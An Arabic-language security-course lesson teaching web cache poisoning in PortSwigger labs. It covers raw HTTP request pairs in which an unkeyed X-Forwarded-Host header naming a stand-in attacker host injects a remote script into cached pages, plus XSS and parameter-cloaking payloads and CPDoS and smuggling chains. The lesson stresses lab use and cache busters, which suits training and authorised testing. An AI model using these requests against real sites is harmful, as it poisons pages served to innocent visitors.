---
id: LSN-034
title: Web Cache Poisoning (Unkeyed Headers/Cookies, Param Miner, and Cache Buster PoC)
level: 2
module: MOD-04
prereqs: [LSN-001, LSN-002, LSN-018]
concepts: [web-cache-poisoning, cache-key, unkeyed-input, param-miner, cache-buster, fat-get, vary-header]
labs: [LAB-011]
assessment: ASM-003
sources: [SRC-0001, SRC-0025, SRC-0063, SRC-0073]
status: complete
verified: 2026-12-31
---

# `LSN-034`: تسميم التخزين المؤقت للويب (`Web Cache Poisoning`)

بعد هذا الدرس ستستطيع استخدام **`Param Miner`** و**`Cache Buster`** لاكتشاف المدخلات غير المفهرسة (**`Unkeyed Headers`**, **`Unkeyed Cookies`**, **`Unkeyed Query Params`**, و**`Fat GET`**)، والتقاط زوج `HTTP` خام يُثبت انتقال **`X-Cache: miss` → `hit`** مع **`Age`**، وتحويل الانعكاس إلى `Stored XSS` أو `Open Redirect` جماعي داخل مختبرات **`LAB-011`**.

> **قاعدة سلامة لا تُكسر في الإنتاج:** استخدم **دائمًا معامل كسر كاش خاصًا بك (`?cb=<random_string>`)** كي تحصر التجربة بك وحدك ولا تسمّم الصفحة الرئيسية `/` لبقية الزوار!

## الهدف التعليمي

إذا أثّر مدخل **لا يدخل ضمن `Cache Key`** على جسم أو ترويسات استجابة مخزنة مؤقتًا (`Cache-Control: public`)، تصبح كل زيارة لاحقة للمسار تتلقى **استجابتك المسمومة**. وتظهر الأرباح الكبرى حين يجمع الصياد هذه الآلية مع `XSS` أو `Cookie` غير متوقعة أو `Request Smuggling` (`Basecamp #919175`).

---

## 1) كيف تبني `PoC` خامًا كاملًا (`MISS → HIT`)؟

### الخطوة 1 — طلب التسميم (`Cache Buster` + `Unkeyed Header`)
```http
GET /?cb=test9812 HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
X-Forwarded-Host: attacker-canary.invalid
```
**الاستجابة الأولى (من الخادم الخلفي — `miss`):**
```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Cache-Control: max-age=30
Age: 0
X-Cache: miss

...
<script type="text/javascript" src="//attacker-canary.invalid/resources/js/tracking.js"></script>
...
```

### الخطوة 2 — طلب الضحية النظيف (**بلا `X-Forwarded-Host`!**)
```http
GET /?cb=test9812 HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
```
**الاستجابة الثانية (من الكاش — `hit` مع بقاء الانعكاس!):**
```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Cache-Control: max-age=30
Age: 7
X-Cache: hit

...
<script type="text/javascript" src="//attacker-canary.invalid/resources/js/tracking.js"></script>
...
```

**لماذا يقنع هذا الزوج أي `Triager` خلال 30 ثانية؟**
1. الطلب الأول يثبت `X-Cache: miss` و`Age: 0` وانعكاس `Unkeyed Header`.
2. الطلب الثاني **نظيف تمامًا** بلا الرأس المحقون، ومع ذلك يعيد `X-Cache: hit` و`Age: 7` **بنفس الحمولة**!
3. عند استهداف `alert(document.cookie)` أو `alert(1)` داخل المختبر، يكتمل الإثبات من منظور زائر بريء.

```mermaid
flowchart LR
    R1["طلب 1: /?cb=test9812 + X-Forwarded-Host"] --> C["Cache (المفتاح = /?cb=test9812 فقط)"]
    C -->|"X-Cache: miss / Age: 0"| O["Origin يعكس الرأس في HTML/JS"]
    O -->|"Cache-Control: max-age=30"| C
    R2["طلب 2 نظيف: /?cb=test9812 (بلا الرأس)"] --> C
    C -->|"X-Cache: hit / Age: 7"| V["تُسلَّم الحمولة المسمومة للضحية!"]
```

---

## 2) لا تبحث في `X-Forwarded-Host` وحده! (`Unkeyed Inputs` الشائعة)

| الفئة | أمثلة تُفحص بـ **`Param Miner`** | مثال حقيقي مفصح عنه |
|---|---|---|
| **رؤوس `X-*` غير قياسية** | `X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Original-URL`, `X-Rewrite-URL`, `X-Forwarded-Prefix`, `X-Host` | [Shopify #977851](https://hackerone.com/reports/977851) (`X-Forwarded-Host`) |
| **كوكيز غير مفهرسة (`Unkeyed Cookies`)** | كوكيز اللغة/التجارب مثل `fehost=...`, `lang=...`, `hav=...` | **[Expedia #1760213](https://hackerone.com/reports/1760213)** (`Cookie: hav` ← `Stored XSS`) |
| **معاملات استعلام محذوفة (`UTM`/`Cloaking`)** | `utm_content`, `utm_source` أو خدعة `;` مقابل `&` (`Parameter Cloaking`) | مسارات تسويق تدمج معاملًا محذوفًا من `Cache Key` |
| **`Fat GET`** | طلب `GET` يحمل جسم `x=1&cb=...` يقرؤه `Origin` ويتجاهله الكاش | `GET /js/geolocate.js` مع `callback=alert(1)` في الـ `Body` |
| **`CPDoS` (حظر الخدمة عبر الكاش)** | منفذ مغلق في `Host` أو رأس ضخم/غير صالح يُخزَّن كـ `400/502` | [Shopify #1096609](https://hackerone.com/reports/1096609) |
| **سلسلة `Smuggling + Cache`** | تهريب طلب يعكس استجابة غير مصرح بها لصفحة مخزّنة | [Basecamp #919175](https://hackerone.com/reports/919175) |

---

## 3) خطوات تشغيل **`Param Miner`** وبناء استراتيجية الفحص الكاملة (`LAB-011`)

1. افتح الطلب في `Repeater` (أو كليك يمين في `HTTP History`) ← **`Extensions -> Param Miner -> Guess headers`**.
2. فعّل **`Add dynamic cachebuster`** داخل إعدادات `Param Miner` حتى لا تسمّم حركة الآخرين أثناء الفحص!
3. راجع **`Dashboard -> Issue activity`** أو نافذة **`Output`** في `Extensions` لرصد أي رأس أظهر انعكاسًا أو غيّر `Content-Length`/`Status`.
4. كرّر العملية مع **`Guess params`** لاكتشاف معاملات الاستعلام غير المفهرسة أو `Parameter Cloaking` (`?utm_content=x;callback=alert(1)`).
5. انقل النتيجة فورًا إلى `Repeater` والتقط زوج `MISS → HIT` اليدوي.

### جدول تشخيص ترويسات الكاش الحقيقية عبر أشهر المزودين

| الترويسة | المزوّد الشائع | دلالة التخزين الفعلي | كيف تحسب عمر النسخة؟ |
|---|---|---|---|
| `X-Cache: Miss / Hit from cloudfront` | `AWS CloudFront` | تم التخزين عند ظهور `Hit` | راقب `Age` بالثواني |
| `CF-Cache-Status: MISS / HIT / DYNAMIC / BYPASS` | `Cloudflare` | `DYNAMIC` تعني غير مخزّن افتراضيًا (لا تهدر وقتك بلا قاعدة كاش!) | راقب `Age` و`Cache-Control` |
| `X-Cache: MISS / HIT` + `X-Cache-Hits` | `Fastly / Varnish` | ارتفاع `X-Cache-Hits` يثبت قراءة النسخة المخزّنة | قارن `Age` بين الطلبين |
| `X-Nextjs-Cache: MISS / HIT / STALE` | `Next.js / Vercel` | كاش `ISR` أو `use cache` الحديث | انتبه لتسريب `RSC` بين حسابين |

### أخطاء `Triage` الشائعة في `Web Cache Poisoning`
- **الإبلاغ عن انعكاس رأس في طلب `MISS` فقط دون إثبات `HIT` على طلب نظيف:** غالبًا يُغلق **`Informative`/`N/A`** لأن التأثير يبقى محصورًا بالمهاجم نفسه!
- **تسميم `Cache` عبر `Header` يؤثّر على `200 OK` لكن بلا أثر ملموس:** إذا انعكس `X-Forwarded-Host` داخل تعليق `HTML` غير تنفيذي فقط ولا يولّد `XSS` أو `Redirect` أو `CPDoS`، فالأثر ضعيف جدًا؛ ابحث عن **موضع تحميل `script src`** أو **`meta refresh`** أو **ملف `JS`/`JSON` عام** يستهلكه التطبيق.
- **نسيان أن `Parameter Cloaking` يعمل عبر `;` و`&`:** بعض الخوادم الخلفية (`Ruby`, `Rails`, `Spring`) تعامل الفاصلة المنقوطة `;` كفاصل معاملات بينما يراها الـ `CDN` جزءًا من معامل `utm_content` المستثنى من مفتاح الكاش!
- **الاستسلام عند ظهور `Vary: Origin`:** تأكّد هل `Vary` يحوي الرأس الذي اختبرته تحديدًا (`X-Forwarded-Host`؟ كوكي `lang`؟) أم رأسًا آخر فقط.
- **اختبار **`Cache Key Normalization`**:** أحيانًا تحذف بوابة الكاش الشرطات المائلة المزدوجة أو أحرف الحالة الكبيرة بينما تعكسها صفحة `301`/`302` (`Location`) فتُخزّن إعادة التوجيه المسمومة لكل زوار الصفحة!
- **حذر أخلاقي وتشغيلي:** إذا أظهر اختبارك `X-Cache: hit` على مسار عام بعد نسيان `Cache Buster`، توقّف فورًا وأبلغ فريق البرنامج كي ينظّف الكاش (`Purge`) ولا تعِد إرسال الطلب المسموم.

---

## 4) خطوات التطبيق العملية (`LAB-011` — `PortSwigger`)
1. حلّ مختبر **`Web cache poisoning with an unkeyed header`** والتقط زوج `MISS/HIT` أعلاه.
2. حلّ مختبر **`Web cache poisoning with multiple headers`** (سلسلة `X-Forwarded-Scheme` + `X-Forwarded-Host`).
3. حلّ مختبر **`Web cache poisoning via an unkeyed query string`** ومختبر **`Parameter cloaking`** باستخدام `Param Miner`.
4. **قائمة الصيّاد السريعة (`60-Second Checklist`) لتسميم الكاش دون إضرار:**
   - لا تختبر أي مسار إلا بعد إضافة **`?cb=RANDOM`** والتحقق من `X-Cache: miss` ثم `hit` على نفس `cb`!
   - ابحث أولًا عن **ملفات `JS` و`JSON` و`HTML` عامة** تحمل `Cache-Control: public` أو `max-age > 0` و`Age` متصاعدًا.
   - إذا انعكس الرأس `X-Forwarded-Host` في مسار إعادة توجيه `301/302` (`Location: https://canary/...`) على صفحة تحمل ملف `.js`، فهذه **سلسلة `Stored XSS` واسعة الأثر** عبر الكاش — وجّه فحصك فورًا إلى كل استدعاءات `script src` النسبية والكوكيز غير المفهرسة (`Unkeyed Cookies`)!
   - بعد التقاط زوج `MISS → HIT` كامل بالزمن و`Age`، احذف الطلب من `Intruder` ولا تكرّر الإرسال على مسارات الإنتاج!
5. *(اختياري — سكربت `Python`)*: جرّب القالب `ب` في [quiet-automation-and-delta-recon.md](../../../06_recon-and-bb/quiet-automation-and-delta-recon.md) على `localhost`.
6. **ترابط مع `Stack 2026` والسلاسل:** راجع في [MOD-STACK-2026](../../../06_modern-stack-2026/README.md) كيف تتفاعل طبقات `Next.js App Router` و`Edge/CDN` مع ترويسة `RSC: 1` و`next-router-state-tree` — عند نسيان إدراج ترويسة `RSC` أو `x-nextjs-data` في مفتاح الكاش، يمكن تخزين استجابة `JSON/RSC` بدل `HTML` أو تسميم صفحة عامة لآلاف الزوار (`CPDoS` أو تسريب بيانات جلسة إذا غاب `Vary`)!

## التمارين
انتقل إلى [exercises.md](exercises.md). الحلول المعزولة في [SOL-L2-06.md](../../../04_solutions/SOL-L2-06.md).

## الفرق عن `Web Cache Deception` (`LSN-035`) + بونص الإصلاح
- `Cache Poisoning`: **تحقن ردًا ضارًا ليقرأه غيرك.** (`Cache Deception`: **تخزّن ردًا خاصًا بضحية لتقرأه أنت.**)
- *(بونص إصلاح اختياري)*: عدم الثقة بـ `X-Forwarded-*`، إدراج المدخلات المؤثرة في `Cache Key` أو `Vary`، وإصلاح `XSS`/`Redirect` الجذري.

## مصادر مرجعية محققة
- `SRC-0001`: [RFC 9110](https://datatracker.ietf.org/doc/rfc9110) · `SRC-0073`: [PortSwigger Web Cache Poisoning](https://portswigger.net/web-security/web-cache-poisoning)
- [Expedia #1760213](https://hackerone.com/reports/1760213) · [Shopify #977851](https://hackerone.com/reports/977851) · [Shopify #1096609](https://hackerone.com/reports/1096609)

## شرط الإتقان القابل للقياس (`Hunting-First`)
تُعد متقنًا عند: **(1)** حل 3 مختبرات فعلية في `PortSwigger Web Cache Poisoning` (`Solved`)، **(2)** استخدام `Param Miner` مع `Cache Buster`، **(3)** حفظ زوج `HTTP` خام يظهر فيه `X-Cache: miss → hit` و`Age`، و**(4)** تحقيق `>= 4/5` في [self-check.md](self-check.md).
